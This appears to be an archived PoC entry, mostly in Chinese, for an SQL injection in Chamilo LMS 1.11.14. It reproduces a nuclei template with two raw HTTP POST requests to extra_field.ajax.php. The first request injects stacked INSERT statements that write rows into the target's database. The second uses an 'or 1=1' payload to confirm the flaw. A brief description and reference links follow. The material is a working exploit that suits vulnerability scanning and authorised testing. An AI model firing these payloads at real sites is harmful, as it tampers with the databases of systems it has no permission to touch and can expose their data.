---
title: 'chamilo-lms-sqli: Chamilo 1.11.14 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: chamilo-lms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/chamilo-lms-sqli.yaml
biupoc_url: https://poc.biu.life/ti/yXpK7SqsIgMZbxojZaOpBIRfNY6EGk3C33NhSHmMKJ7m6DeriNmJfHMa-dhE3jiZE8doVVf0u6EKYxgZOrGhuUD2Kw
references:
- https://infosecwriteups.com/chamilo-lms-1-11-14-analysis-of-two-blind-sql-injection-vulnerabilities-c04643fe637d
- https://pentest-tools.com/vulnerabilities-exploits/chamilo-11114-sql-injection_25839
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/chamilo-lms-sqli.yaml
- https://github.com/chamilo/chamilo-lms/security/advisories/GHSA-5296-jxrr-pfwj
- https://nvd.nist.gov/vuln/detail/CVE-2021-35414
- https://www.exploit-db.com/exploits/49867
- https://packetstormsecurity.com/files/162572/Chamilo-LMS-1.11.14-Remote-Code-Execution.html
- https://www.sentinelone.com/vulnerability-database/cve-2026-28430/
- https://www.thehackerwire.com/chamilo-lms-sql-injection-cve-2026-30881/
- https://github.com/andrejspuler/writeups/blob/main/chamilo-lms/README.md
---

# chamilo-lms-sqli: Chamilo 1.11.14 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yXpK7SqsIgMZbxojZaOpBIRfNY6EGk3C33NhSHmMKJ7m6DeriNmJfHMa-dhE3jiZE8doVVf0u6EKYxgZOrGhuUD2Kw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：chamilo-lms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Chamilo 1.1.14 contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: chamilo-lms-sqli

info:
  name: Chamilo 1.11.14 - SQL Injection
  author: undefl0w
  severity: critical
  description: Chamilo 1.1.14 contains a SQL injection vulnerability. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://packetstormsecurity.com/files/162572/Chamilo-LMS-1.11.14-Remote-Code-Execution.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    max-request: 2
  tags: chamilo,sqli,vuln

http:
  - raw:
      - |
        POST /main/inc/ajax/extra_field.ajax.php?a=search_options_from_tags HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        type=image&field_id=image&tag=image&from=image&search=image&options=["test'); INSERT INTO extra_field_rel_tag(field_id, tag_id, item_id) VALUES (16, 16, 16); INSERT INTO extra_field_values(field_id, item_id,value) VALUES (16, 16,'{{randstr}}'); INSERT INTO extra_field_options(option_value) VALUES ('{{randstr}}'); INSERT INTO tag (id, tag, field_id,count) VALUES(16, '{{randstr}}', 16,0) ON DUPLICATE KEY UPDATE     tag='{{randstr}}', field_id=16, count=0;  -- "]
      - |
        POST /main/inc/ajax/extra_field.ajax.php?a=search_options_from_tags HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        type=image&field_id=image&tag=image&from=image&search=image&options=["test') or 1=1 -- "]

    matchers:
      - type: dsl
        dsl:
          - 'contains(body_2, "{{randstr}}")'
# digest: 4a0a00473045022100d5cb5e1bf46accc32009cdd2ab0c7607f12564628df09fa7466a08ac76b771830220516bdff7ac33d5d5c9d24c56f862e824b0d6b0c19a65313a314bf353517d8a0c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_chamilo-lms-sqli-chamilo-1-11-14-sql-injection.yaml`](../../pocs/2025/2025_chamilo-lms-sqli-chamilo-1-11-14-sql-injection.yaml)


## 参考链接

- https://infosecwriteups.com/chamilo-lms-1-11-14-analysis-of-two-blind-sql-injection-vulnerabilities-c04643fe637d
- https://pentest-tools.com/vulnerabilities-exploits/chamilo-11114-sql-injection_25839
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/chamilo-lms-sqli.yaml
- https://github.com/chamilo/chamilo-lms/security/advisories/GHSA-5296-jxrr-pfwj
- https://nvd.nist.gov/vuln/detail/CVE-2021-35414
- https://www.exploit-db.com/exploits/49867
- https://packetstormsecurity.com/files/162572/Chamilo-LMS-1.11.14-Remote-Code-Execution.html
- https://www.sentinelone.com/vulnerability-database/cve-2026-28430/
- https://www.thehackerwire.com/chamilo-lms-sql-injection-cve-2026-30881/
- https://github.com/andrejspuler/writeups/blob/main/chamilo-lms/README.md
